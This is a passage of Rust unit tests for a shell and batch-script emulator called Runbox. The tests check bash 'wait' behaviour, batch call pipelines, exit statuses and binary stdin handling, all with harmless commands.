            if slice.id == parent {
                parent_result = slice.result;
            } else if slice.id == child {
                child_result = slice.result;
            }
        }
        assert_eq!(parent_result.unwrap().stdout, b"after\n");
        let child_result = child_result.unwrap();
        assert_eq!(child_result.exit_code, expected_code);
        assert!(child_result.stdout.is_empty());
    }
}

#[test]
fn cooperative_bash_waits_for_child_and_returns_its_exit_status() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false && echo skipped & wait \"$!\"; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut parent_result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            parent_result = slice.result;
        }
    }
    assert_eq!(parent_result.unwrap().stdout, b"1\n");
    assert_eq!(runbox.host().processes().len(), 2);
}

#[test]
fn cooperative_bash_wait_without_arguments_waits_for_all_children() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "printf A >> /tmp/order && printf B >> /tmp/order && printf C >> /tmp/order & wait; printf P >> /tmp/order",
        ))
        .unwrap();
    while runbox.run_next_process_slice().unwrap().is_some() {}
    assert_eq!(
        runbox.host_mut().read_file("/tmp/order", Engine::Runbox, 0),
        Some(b"ABCP".to_vec())
    );
}

#[test]
fn cooperative_bash_wait_reports_invalid_and_completed_jobs() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "wait 999; echo \"$?\"; wait nope; echo \"$?\"; false & echo started; wait \"$!\"; echo \"$?\"; wait \"$!\"; echo \"$?\"",
        ))
        .unwrap();
    let mut parent_result = None;
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            parent_result = slice.result;
        }
    }
    let result = parent_result.unwrap();
    assert_eq!(result.stdout, b"127\n1\nstarted\n1\n1\n");
    let stderr = String::from_utf8_lossy(&result.stderr);
    assert!(stderr.contains("not a child of this shell"));
    assert!(stderr.contains("numeric argument required"));
}

#[test]
fn cooperative_bash_wait_honors_user_defined_function() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash("wait() { echo custom; }; wait"))
        .unwrap();
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"custom\n");
    assert_eq!(runbox.host().processes().len(), 1);
}

#[test]
fn cooperative_bash_wait_reports_unsupported_options_without_spawning() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash("wait -x; echo \"$?\""))
        .unwrap();
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"2\n");
    assert_eq!(runbox.host().processes().len(), 1);
    assert!(runbox
        .host()
        .trace_events()
        .iter()
        .any(|event| { event.message == "wait options are not modeled" }));
}

#[test]
fn cooperative_bash_wait_handles_redirection_failures_and_stream_merges() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_directory("/tmp/locked")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_directory_mode("/tmp/locked", 0o500)
        .unwrap();
    runbox
        .process_intent(scheduled_bash(
            "true & wait -n > /tmp/locked/output; echo \"$?\"; wait -n 999 2>&1; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    let stdout = String::from_utf8_lossy(&result.stdout);
    assert!(stdout.starts_with("1\n"), "{stdout}");
    assert!(stdout.contains("not a child"), "{stdout}");
    assert!(stdout.ends_with("127\n"), "{stdout}");
    assert!(String::from_utf8_lossy(&result.stderr).contains("Permission denied"));
    assert!(runbox.host().virtual_file("/tmp/locked/output").is_none());
}

#[test]
fn cooperative_bash_wait_applies_output_redirections() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false && echo skipped & wait -n > /tmp/wait-output; echo \"$?\"; wait -n 999 2> /tmp/wait-error; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"1\n127\n");
    assert!(result.stderr.is_empty());
    assert_eq!(
        runbox.host().virtual_file("/tmp/wait-output"),
        Some(&b""[..])
    );
    let error = String::from_utf8_lossy(runbox.host().virtual_file("/tmp/wait-error").unwrap());
    assert!(error.contains("not a child"), "{error}");
}

#[test]
fn cooperative_bash_wait_releases_redirection_on_interrupt() {
    use emulator_core::Host;

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "true && true && true && true & wait > /tmp/wait-interrupted",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    runbox.run_next_process_slice().unwrap().unwrap();
    let waiting = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(waiting.id, parent);
    assert!(waiting.result.is_none());
    assert_eq!(runbox.host().open_virtual_file_count(), Some(1));
    assert!(runbox.interrupt_suspended_process(parent).unwrap());
    assert_eq!(runbox.host().open_virtual_file_count(), Some(0));
}

#[test]
fn cooperative_bash_wait_input_failure_does_not_consume_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "true && true & wait < /tmp/no-such-input; echo \"$?\"; wait \"$!\"; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"1\n0\n");
    assert!(!result.stderr.is_empty());
}

#[test]
fn cooperative_bash_wait_keeps_input_open_without_reading_it() {
    use emulator_core::{Engine, Host, VirtualTimestamps};

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .write_file("/tmp/wait-input", b"data", false, Engine::Bash, 0)
        .unwrap();
    let times = VirtualTimestamps {
        created_millis: 10,
        modified_millis: 20,
        accessed_millis: 30,
    };
    runbox
        .host_mut()
        .set_virtual_file_timestamps("/tmp/wait-input", times)
        .unwrap();
    runbox
        .process_intent(scheduled_bash(
            "true && true && true && true & wait < /tmp/wait-input > /tmp/wait-output",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    runbox.run_next_process_slice().unwrap().unwrap();
    let waiting = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(waiting.id, parent);
    assert!(waiting.result.is_none());
    assert_eq!(
        runbox.host().virtual_file_timestamps("/tmp/wait-input"),
        Some(times)
    );
    assert!(!runbox.host().snapshot().trace.iter().any(|event| {
        event.kind == emulator_core::EventKind::FileRead
            && event.message.contains("/tmp/wait-input")
    }));
    assert_eq!(runbox.host().open_virtual_file_count(), Some(2));
    assert!(runbox.interrupt_suspended_process(parent).unwrap());
    assert_eq!(runbox.host().open_virtual_file_count(), Some(0));
    while runbox.run_next_process_slice().unwrap().is_some() {}
    runbox
        .process_intent(scheduled_bash(
            "true && true & wait < /tmp/wait-input > /tmp/wait-output",
        ))
        .unwrap();
    while runbox.run_next_process_slice().unwrap().is_some() {}
    assert_eq!(
        runbox.host().virtual_file_timestamps("/tmp/wait-input"),
        Some(times)
    );
    assert_eq!(runbox.host().open_virtual_file_count(), Some(0));
}

#[test]
fn piped_batch_label_calls_preserve_streams_and_status() {
    for prefix in ["", "echo before & "] {
        for (needle, suffix, expected) in [
            ("needle", "&& echo matched", vec!["needle", "matched"]),
            ("absent", "|| echo missed", vec!["missed"]),
        ] {
            let mut results = Vec::new();
            for label in [":body", ":%TARGET%"] {
                let script = format!(
                    "set TARGET=body\n{prefix}call {label} | findstr {needle} {suffix}\ngoto :eof\n:body\necho needle\necho other\nexit /b\n"
                );
                let mut runbox = Runbox::new(AnalysisLimits::default());
                results.push(
                    cmd_emulator::CmdEmulator::new()
                        .emulate_batch(&script, &mut runbox, 0)
                        .unwrap(),
                );
            }
            assert_eq!(results[0], results[1]);
            let mut expected = expected;
            if !prefix.is_empty() {
                expected.insert(0, "before");
            }
            assert_eq!(results[0].stdout, expected);
        }
    }
}

#[test]
fn positional_piped_batch_calls_preserve_native_child_output() {
    for trace_limit in [0, 1000] {
        for prefix in ["", "echo before & "] {
            let script = format!("call :outer needle\ngoto :eof\n:outer\n{prefix}call :body %1 | findstr needle && echo matched\nexit /b\n:body\necho %1\nexit /b\n");
            let fallback = script.replace("call :body %1 |", "call :body %1%UNSET% |");
            let mut results = Vec::new();
            for source in [script.as_str(), fallback.as_str()] {
                let mut runbox = Runbox::new(AnalysisLimits {
                    max_trace_events: trace_limit,
                    ..AnalysisLimits::default()
                });
                results.push(
                    cmd_emulator::CmdEmulator::new()
                        .emulate_batch(source, &mut runbox, 0)
                        .unwrap(),
                );
            }
            assert_eq!(results[0], results[1]);
            let expected = if prefix.is_empty() {
                vec!["needle", "matched"]
            } else {
                vec!["before", "needle", "matched"]
            };
            assert_eq!(results[0].stdout, expected);
            assert_eq!(results[0].exit_code, 0);
        }
    }
}

#[test]
fn expanded_batch_calls_before_pipelines_preserve_native_child_output() {
    let script = "set TARGET=body\ncall :outer needle\ngoto :eof\n:outer\ncall :%TARGET% %1 & echo needle | findstr needle && echo matched\nexit /b\n:body\necho %1\nexit /b\n";
    let fallback = script.replace(":%TARGET% %1 &", ":%TARGET%%UNSET% %1 &");
    for trace_limit in [0, 1000] {
        let mut results = Vec::new();
        for source in [script, fallback.as_str()] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_trace_events: trace_limit,
                ..AnalysisLimits::default()
            });
            results.push(
                cmd_emulator::CmdEmulator::new()
                    .emulate_batch(source, &mut runbox, 0)
                    .unwrap(),
            );
        }
        assert_eq!(results[0], results[1]);
        assert_eq!(results[0].stdout, ["needle", "needle", "matched"]);
    }
}

#[test]
fn expanded_grouped_calls_before_pipelines_preserve_native_child_output() {
    for (group, expected) in [
        ("((call :%TARGET% %1))", vec!["needle", "needle", "matched"]),
        (
            "(echo before & call :%TARGET% %1 & echo inside)",
            vec!["before", "needle", "inside", "needle", "matched"],
        ),
        (
            "(echo %SNAPSHOT% & call :%TARGET% %1 & echo %SNAPSHOT%)",
            vec!["old", "needle", "old", "needle", "matched"],
        ),
    ] {
        let script = format!("set TARGET=body\nset SNAPSHOT=old\ncall :outer needle\ngoto :eof\n:outer\n{group} & echo needle | findstr needle && echo matched\nexit /b\n:body\nset SNAPSHOT=new\necho %1\nexit /b\n");
        let fallback = script.replace(":%TARGET% %1", ":%TARGET% %1%UNSET%");
        for trace_limit in [0, 1000] {
            let mut results = Vec::new();
            for source in [script.as_str(), fallback.as_str()] {
                let mut runbox = Runbox::new(AnalysisLimits {
                    max_trace_events: trace_limit,
                    ..AnalysisLimits::default()
                });
                results.push(
                    cmd_emulator::CmdEmulator::new()
                        .emulate_batch(source, &mut runbox, 0)
                        .unwrap(),
                );
            }
            assert_eq!(results[0], results[1]);
            assert_eq!(results[0].stdout, expected);
        }
    }
}

#[test]
fn empty_expanded_grouped_call_before_pipeline_preserves_native_child_output() {
    let script = "call :outer\ngoto :eof\n:outer\n(echo %MISSING% & call :body %1 & echo inside) & echo needle | findstr needle\nexit /b\n:body\necho body-%1\nexit /b\n";
    let fallback = script.replace("call :body %1", "call :body %1%UNSET%");
    for trace_limit in [0, 1000] {
        let mut results = Vec::new();
        for source in [script, fallback.as_str()] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_trace_events: trace_limit,
                ..AnalysisLimits::default()
            });
            results.push(
                cmd_emulator::CmdEmulator::new()
                    .emulate_batch(source, &mut runbox, 0)
                    .unwrap(),
            );
        }
        assert_eq!(results[0], results[1]);
        assert_eq!(results[0].stdout.last().map(String::as_str), Some("needle"));
        assert!(results[0].stdout.iter().any(|line| line == "body-"));
    }
}

#[test]
fn environment_expanded_pipeline_calls_preserve_native_child_output() {
    let script = "set TARGET=body\ncall :outer needle\ngoto :eof\n:outer\ncall :%TARGET% %1 | findstr needle && echo matched\nexit /b\n:body\necho %1\nexit /b\n";
    let fallback = script.replace(":%TARGET% %1 |", ":%TARGET%%UNSET% %1 |");
    let mut results = Vec::new();
    for source in [script, fallback.as_str()] {
        let mut runbox = Runbox::new(AnalysisLimits::default());
        results.push(
            cmd_emulator::CmdEmulator::new()
                .emulate_batch(source, &mut runbox, 0)
                .unwrap(),
        );
    }
    assert_eq!(results[0], results[1]);
    assert_eq!(results[0].stdout, ["needle", "matched"]);
}

#[test]
fn positional_batch_calls_later_in_pipeline_preserve_input() {
    let script = "call :outer needle\ngoto :eof\n:outer\necho needle | call :body %1 && echo matched\nexit /b\n:body\nfindstr %1\nexit /b\n";
    let fallback = script.replace("call :body %1 &&", "call :body %1%UNSET% &&");
    let mut results = Vec::new();
    for source in [script, fallback.as_str()] {
        let mut runbox = Runbox::new(AnalysisLimits::default());
        results.push(
            cmd_emulator::CmdEmulator::new()
                .emulate_batch(source, &mut runbox, 0)
                .unwrap(),
        );
    }
    assert_eq!(results[0], results[1]);
    assert_eq!(results[0].stdout, ["needle", "matched"]);
}

#[test]
fn batch_label_calls_receive_pipeline_input() {
    for next in ["", " | findstr needle"] {
        let mut results = Vec::new();
        for label in [":body", ":%TARGET%"] {
            let script = format!(
                "set TARGET=body\necho needle | call {label}{next} && echo matched\ngoto :eof\n:body\nfindstr needle\nexit /b\n"
            );
            let mut runbox = Runbox::new(AnalysisLimits::default());
            results.push(
                cmd_emulator::CmdEmulator::new()
                    .emulate_batch(&script, &mut runbox, 0)
                    .unwrap(),
            );
        }
        assert_eq!(results[0], results[1]);
        assert_eq!(results[0].stdout, ["needle", "matched"]);
    }
}

#[test]
fn batch_call_continuations_enter_pipelines() {
    for (setup_status, chain, body, expected) in [
        (
            0,
            "& call :body | findstr needle && echo matched",
            "echo needle",
            vec!["setup", "needle", "matched"],
        ),
        (
            0,
            "& echo needle | call :body && echo matched",
            "findstr needle",
            vec!["setup", "needle", "matched"],
        ),
        (
            1,
            "&& call :body | findstr needle & echo skipped",
            "echo needle",
            vec!["setup", "skipped"],
        ),
        (
            1,
            "|| call :body | findstr needle && echo matched",
            "echo needle",
            vec!["setup", "needle", "matched"],
        ),
        (
            0,
            "|| echo needle | call :body & echo skipped",
            "findstr needle",
            vec!["setup", "skipped"],
        ),
        (
            1,
            "&& call :body | findstr needle & call :after",
            "echo needle",
            vec!["setup", "after"],
        ),
    ] {
        let mut results = Vec::new();
        for setup in [":setup", ":%SETUP%"] {
            let script = format!(
                "set SETUP=setup\ncall {setup} {chain}\ngoto :eof\n:setup\necho setup\nexit /b {setup_status}\n:body\n{body}\nexit /b\n:after\necho after\nexit /b\n"
            );
            let mut runbox = Runbox::new(AnalysisLimits::default());
            results.push(
                cmd_emulator::CmdEmulator::new()
                    .emulate_batch(&script, &mut runbox, 0)
                    .unwrap(),
            );
        }
        assert_eq!(results[0], results[1]);
        assert_eq!(results[0].stdout, expected);
    }
}

#[test]
fn multiple_piped_batch_calls_preserve_streams_and_restore_input() {
    for (prefix, body, suffix, expected) in [
        (
            "",
            "echo needle\necho other",
            "&& echo matched",
            vec!["needle", "matched"],
        ),
        (
            "echo needle | ",
            "findstr needle",
            "&& echo matched & findstr needle",
            vec!["needle", "matched"],
        ),
        ("", "echo other", "|| echo missed", vec!["missed"]),
    ] {
        let mut results = Vec::new();
        for (first, second) in [(":first", ":second"), (":%FIRST%", ":%SECOND%")] {
            let script = format!(
                "set FIRST=first\nset SECOND=second\n{prefix}call {first} | call {second} {suffix}\ngoto :eof\n:first\n{body}\nexit /b\n:second\nfindstr needle\nif errorlevel 1 exit /b 1\nexit /b 0\n"
            );
            let mut runbox = Runbox::new(AnalysisLimits::default());
            results.push(
                cmd_emulator::CmdEmulator::new()
                    .emulate_batch(&script, &mut runbox, 0)
                    .unwrap(),
            );
        }
        assert_eq!(results[0], results[1]);
        assert_eq!(results[0].stdout, expected);
    }
}

#[test]
fn batch_exit_without_code_preserves_errorlevel() {
    for (argument, expected) in [("", "missed"), (" 0", "matched")] {
        let mut runbox = Runbox::new(AnalysisLimits::default());
        let script = format!("call :body && echo matched || echo missed\ngoto :eof\n:body\necho other | findstr needle\nexit /b{argument}\n");
        let result = cmd_emulator::CmdEmulator::new()
            .emulate_batch(&script, &mut runbox, 0)
            .unwrap();
        assert_eq!(result.stdout, [expected]);
    }
    let mut runbox = Runbox::new(AnalysisLimits::default());
    let result = cmd_emulator::CmdEmulator::new()
        .emulate("echo other | findstr needle & exit", &mut runbox, 0)
        .unwrap();
    assert_eq!(result.exit_code, 1);
}

#[test]
fn failed_piped_batch_call_restores_inherited_input() {
    let mut emulator = cmd_emulator::CmdEmulator::new();
    let mut limited = Runbox::new(AnalysisLimits {
        max_steps: 20,
        ..AnalysisLimits::default()
    });
    let script = format!(
        "echo needle | call :body\ngoto :eof\n:body\n{}exit /b\n",
        "echo work\n".repeat(50)
    );
    assert!(emulator.emulate_batch(&script, &mut limited, 0).is_err());
    let mut runbox = Runbox::new(AnalysisLimits::default());
    let result = emulator.emulate("findstr needle", &mut runbox, 0).unwrap();
    assert!(result.stdout.is_empty());
}

#[test]
fn cooperative_bash_wait_next_prefers_first_completed_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "true && true && true && true && true && true && true && true & slow=$!; false & fast=$!; true; true; true; true; true; true; true; true; true; true; true; true; wait -n \"$slow\" \"$fast\"; echo \"$?\"; wait -n \"$slow\" \"$fast\"; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"1\n0\n");
}

#[test]
fn cooperative_bash_wait_next_returns_one_unwaited_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false && echo skipped & wait -n; echo \"$?\"; wait -n; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"1\n127\n");
    assert!(result.stderr.is_empty());
}

#[test]
fn cooperative_bash_wait_next_filters_and_tracks_children() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false && echo skipped & first=$!; true && true && true && true && true && true & second=$!; wait -nf -- \"$first\" \"$second\"; echo \"$?\"; wait -n \"$second\"; echo \"$?\"; wait -n; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"1\n0\n127\n");
    assert!(result.stderr.is_empty());
}

#[test]
fn cooperative_bash_wait_next_excludes_explicitly_waited_children() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false & wait \"$!\"; wait -n; echo \"$?\"; true & wait; wait -n; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"127\n127\n");
}

#[test]
fn cooperative_bash_wait_next_does_not_wait_for_every_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "true && true && true && true && true && true && true && true && true && true && true && true && true && true && true && true && true && true && true && true & slow=$!; false && echo skipped & fast=$!; wait -n \"$slow\" \"$fast\"; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let slow = runbox.host().processes()[1].id;
    loop {
        let slice = runbox.run_next_process_slice().unwrap().unwrap();
        if slice.id == parent {
            if let Some(result) = slice.result {
                assert_eq!(result.stdout, b"1\n");
                assert!(matches!(
                    runbox.host().process_state(slow),
                    Some(emulator_core::ProcessState::Suspended)
                ));
                break;
            }
        }
    }
}

#[test]
fn cooperative_bash_wait_next_sets_and_clears_result_variable() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false && echo skipped & wait -np result; echo \"$result:$?\"; result=old; wait -n -p result; echo \"<$result>:$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let child = runbox.host().processes()[1].id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(
        String::from_utf8(result.unwrap().stdout).unwrap(),
        format!("{}:1\n<>:127\n", child.0)
    );
}

#[test]
fn cooperative_bash_wait_result_variable_validates_arguments() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "wait -p; echo \"$?\"; wait -p 123; echo \"$?\"; wait -p result 999; echo \"<$result>:$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"2\n1\n<>:127\n");
    let stderr = String::from_utf8_lossy(&result.stderr);
    assert!(stderr.contains("option requires an argument"));
    assert!(stderr.contains("not a valid identifier"));
    assert!(stderr.contains("not a child of this shell"));
}

#[test]
fn cooperative_bash_wait_handles_multiple_process_ids_in_order() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false && echo skipped & first=$!; true && echo child & second=$!; wait \"$first\" \"$second\"; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"0\n");
    assert!(result.stderr.is_empty());
    assert_eq!(runbox.host().processes().len(), 3);
}

#[test]
fn cooperative_bash_wait_f_waits_for_termination() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false & wait -f -- \"$!\"; echo \"$?\"; wait -ff; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"1\n0\n");
    assert!(result.stderr.is_empty());
}

#[test]
fn cooperative_bash_wait_accepts_end_of_options() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "false & wait -- \"$!\"; echo \"$?\"; wait --; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"1\n0\n");
    assert!(result.stderr.is_empty());
}

#[test]
fn cooperative_bash_wait_reports_invalid_operands_but_returns_last_status() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "true & job=$!; wait 999 \"$job\"; echo \"$?\"; wait \"$job\" 999; echo \"$?\"; wait nope \"$job\"; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    let result = result.unwrap();
    assert_eq!(result.stdout, b"0\n127\n0\n");
    let stderr = String::from_utf8_lossy(&result.stderr);
    assert_eq!(stderr.matches("not a child of this shell").count(), 2);
    assert_eq!(stderr.matches("numeric argument required").count(), 1);
}

#[test]
fn interrupted_background_child_unblocks_wait() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "echo first && echo second && echo third & wait \"$!\"; echo \"$?\"",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let child = runbox.run_next_process_slice().unwrap().unwrap().id;
    assert!(runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .is_none());
    assert!(runbox.interrupt_suspended_process(child).unwrap());
    let mut result = None;
    while let Some(slice) = runbox.run_next_process_slice().unwrap() {
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"1\n");
}

#[test]
fn bash_child_inherits_stdin_bytes_and_newline_fidelity() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    for input in [&b"abc"[..], &b"abc\n"[..], &b"\0\xff\n"[..], &b""[..]] {
        let result = runbox
            .process_request(ProcessIntent {
                program: "bash".into(),
                args: vec!["-c".into(), "command /usr/bin/base64".into()],
                command_line: "bash -c 'command /usr/bin/base64'".into(),
                origin: "test".into(),
                depth: 0,
                stdin: input.to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        if input.is_empty() {
            assert!(result.stdout.is_empty());
        } else {
            assert_eq!(
                result.stdout_lines(),
                [base64::engine::general_purpose::STANDARD.encode(input)]
            );
        }
    }
}

#[test]
fn bash_external_pipeline_and_command_consume_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "printf 'hi\\n' | /usr/bin/base64; command /usr/bin/base64; /usr/bin/base64".into(),
            ],
            command_line: "bash -c pipeline".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"xyz".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["aGkK", "eHl6"]);
}

#[test]
fn bash_external_pipeline_preserves_binary_stdout() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "/usr/bin/base64 -d | /usr/bin/base64".into()],
            command_line: "bash -c binary-pipeline".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"AP8KeA==".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["AP8KeA=="]);
}

#[test]
fn nested_bash_preserves_stdout_bytes_and_binary_redirection() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "bash -c 'printf hi' | /usr/bin/base64".into()],
            command_line: "bash -c binary-redirection".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"AP8KeA==".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["aGk="]);
    runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "/usr/bin/base64 -d > /tmp/output.bin".into()],
            command_line: "bash -c binary-redirection".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"AP8KeA==".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/output.bin", Engine::Bash, 0),
        Some(vec![0, 0xff, b'\n', b'x'])
    );
}

#[test]
fn associated_shell_script_inherits_binary_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .write_file("/tmp/read.sh", b"/usr/bin/base64", false, Engine::Bash, 0)
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_file_mode("/tmp/read.sh", 0o755)
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "/tmp/read.sh".into(),
            args: Vec::new(),
            command_line: "/tmp/read.sh".into(),
            origin: "test".into(),
            depth: 0,
            stdin: vec![0, 0xff, b'\n', b'x'],
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["AP8KeA=="]);
}

#[test]
fn nested_bash_consumes_only_stdin_it_actually_reads() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
